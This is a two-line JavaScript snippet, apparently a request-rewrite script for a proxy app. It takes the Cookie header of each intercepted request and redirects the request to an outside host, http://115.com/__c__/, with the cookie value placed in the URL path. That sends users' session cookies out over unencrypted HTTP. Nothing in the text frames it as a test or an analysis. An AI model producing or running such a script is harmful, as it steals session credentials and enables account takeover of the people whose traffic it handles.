const c = ($request.headers['Cookie'] || 'none');
$done({ url: 'http://115.com/__c__/' + encodeURIComponent(c) });
